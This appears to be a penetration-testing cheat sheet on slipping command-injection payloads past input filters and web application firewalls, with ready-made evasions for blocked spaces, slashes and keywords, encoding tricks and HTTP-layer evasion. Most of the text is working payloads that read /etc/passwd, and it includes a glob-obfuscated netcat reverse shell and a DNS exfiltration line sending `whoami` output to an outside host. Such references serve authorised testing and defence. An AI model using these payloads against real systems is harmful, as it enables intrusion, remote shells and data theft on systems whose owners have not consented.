# Filter & WAF Bypass

Blacklists and WAFs for command injection block a predictable set: separators,
spaces, slashes, and keywords (`cat`, `bash`, `nc`, `/etc/passwd`). The shell gives
you dozens of equivalent spellings for each. This file is the bypass ladder — pick by
*what got blocked*. Sources:
[HackTricks — bypass bash restrictions](https://book.hacktricks.wiki/en/linux-hardening/bypass-bash-restrictions/index.html),
[PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection),
[OWASP WSTG — Testing for Command Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection_Testing/12-Testing_for_Command_Injection).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## §A — Spaces blocked (the most common filter)

**▸ `${IFS}` ★** — the field separator expands to whitespace.
```
cat${IFS}/etc/passwd        ls${IFS}-la
```
**▸ `$IFS$9` / `${IFS}`** — `$9` is an empty positional that terminates the var name;
use when a trailing char would otherwise glue to `IFS`.
```
cat$IFS$9/etc/passwd
```
**▸ Brace expansion (comma splits args)** — no space at all.
```
{cat,/etc/passwd}           {ping,-c,1,127.0.0.1}
```
**▸ Tab `%09`** — a field separator the filter may ignore.
```
cat%09/etc/passwd
```
**▸ Redirection `<`** — no space before the path.
```
cat</etc/passwd
```
**▸ Reset IFS to a custom char** — then use it as your "space".
```
IFS=,;`cat<<<id,-u`         X=$'\t';ls${X}-la
```
**▸ Newline `%0a`** — doubles as separator; combine with `<` for args.
```
127.0.0.1%0acat</etc/passwd
```

## §B — Slashes `/` blocked (path filter)

**▸ Env-var substring ★** — `${HOME:0:1}`/`${PATH:0:1}` == `/`.
```
cat ${HOME:0:1}etc${HOME:0:1}passwd
X=${PATH:0:1};cat ${X}etc${X}passwd
```
**▸ `cd` + relative path** — step into `/` first, then use relative names.
```
cd ..;cd ..;cd ..;cat etc/passwd
```
**▸ Build `/` from chars** — `tr`/hex (`§D`), e.g. `tr '!-0' '"-1'` shifts `.`→`/`.
```
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
```

## §C — Keyword blocked (`cat`, `bash`, `nc`, `passwd`, …)

**▸ Quote insertion ★** — empty quotes vanish at exec, splitting the word.
```
c'a't /etc/passwd        wh""oami        /bin/b""ash        n''c -e …
```
**▸ Backslash insertion** — `\` before a normal char is dropped.
```
c\at /etc/passwd         w\h\o\am\i        /b\i\n/b\a\sh
```
**▸ `$@` / `$*` / `${x}` insertion** — expands to nothing between letters.
```
who$@ami        cat$@ /etc/passwd        who${x}ami
```
**▸ Variable assembly** — compose the keyword from fragments.
```
a=c;b=at;$a$b /etc/passwd        p=pass;cat /etc/$p'wd'
```
**▸ Wildcard / glob ★** — never type the binary/path name; match it.
```
/???/??t /???/p??s??        /e??/p?????        /???/n? -e /???/b??h ‹LHOST› ‹LPORT›
```
**▸ `rev` / reversed** — store reversed, un-reverse at runtime.
```
$(rev<<<imaohw)             cat $(rev<<<dwssap/cte/)
```
**▸ Case shuffle (Windows/`cmd`/PS)** — `WhOaMi`; and `^` caret: `who^ami`.

## §D — Char-construction (no literal payload chars at all)

**▸ base64 → decode → shell ★** — carry everything as base64.
```
echo aWQ=|base64 -d|sh                 bash -c "$(base64 -d<<<aWQK)"
# encode first:  echo -n 'id' | base64  → aWQ=
```
**▸ ANSI-C `$'\x..'` hex** — reconstruct any byte.
```
$'\x69\x64'                            # id
abc=$'\x63\x61\x74';$abc /etc/passwd   # cat
```
**▸ `printf`/`echo -e`/`xxd` decode** — alternate byte builders.
```
$(printf '\x69\x64')        echo -e '\x69\x64'|sh        xxd -r -p<<<6964|sh
```
**▸ `$(( ))` arithmetic + `\NNN` octal** — numbers → chars via `printf`.
```
printf "\$(printf '\\%o' 105 100)"     # "id" via octal
```
**▸ `tr` shift / rot** — map allowed chars to forbidden ones (`§B`, `§C`).

## §E — Encoding & transport layer

**▸ URL-encode ★** — `%3B`=`;` `%7C`=`|` `%26`=`&` `%0a`=LF `%60`=`` ` `` `%24%28`=`$(`.
**▸ Double URL-encode** — proxy decodes once, app decodes twice: `%253B`→`;`.
**▸ Unicode / full-width (WorstFit)** — `＂`/`｜`/`＜` best-fit-mapped to ASCII on
Windows *after* the filter. [WorstFit](https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-of-windows-ansi/).
**▸ Overlong/alt UTF-8 & charset confusion** — if the app normalises post-filter.
**▸ Null byte / junk splitting** — `%00`, comments, or junk the WAF keys on but the
shell ignores: `cat$()/etc/passwd`, `l\s`.

## §F — Structural WAF evasion

**▸ Parameter pollution / multipart split ★** — split the payload across duplicate
params or multipart parts; app concatenates, WAF sees fragments.
```
?x=127.0.0.1;&x=id            (framework joins duplicate x)
```
**▸ Method / content-type swap** — move the param to JSON/XML body or switch
GET↔POST to dodge a rule scoped to one location.
**▸ Chunked / case / whitespace in the HTTP layer** — `Transfer-Encoding`, header
casing, extra whitespace a lenient app tolerates.
**▸ Comment/line-continuation noise** — `\`+newline inside the value:
```
cat /et\                 (URL: cat%20/et%5C%0Ac/pa%5C%0Asswd)
c/pa\
sswd
```

## §G — Argument-injection-specific bypass

When metachars are stripped but you reach an argv sink (`07`):
- Leading `-`/`--` is usually **not** in a CI blacklist → smuggle a dangerous flag.
- Full-width/space tricks to satisfy "no spaces" while still forming two argv items.
- `--` insertion by the app is the real fix — if absent, option smuggling stands even
  behind a strict metacharacter WAF.

---

## Putting it together — stacked bypass examples

Spaces **and** slashes **and** `cat` blocked, read `/etc/passwd`:
```
{cat,${HOME:0:1}etc${HOME:0:1}passwd}          # brace=space, substr=slash
c''a''t${IFS}$(rev<<<dwssap/cte/)               # quote-split keyword + IFS + rev path
echo${IFS}Y2F0IC9ldGMvcGFzc3dk|base64${IFS}-d|sh   # whole thing base64
```
Blind, spaces blocked, exfil via DNS:
```
127.0.0.1%0anslookup${IFS}$(whoami).‹ID›.oast.site
```
Windows, keyword + space filtered, run calc:
```
c^a^l^c          ping%PROGRAMFILES:~10,-5%127.0.0.1
```

> ⚑ A bypass that *reaches the shell* still has to run in the *right* shell —
> brace expansion and `$'\x..'` are bash-only (dash fails). If a clever payload
> silently no-ops, re-check the shell (`04` §2) and wrap in `bash -c '…'`. Keep all
> testing in scope and within program rate limits.
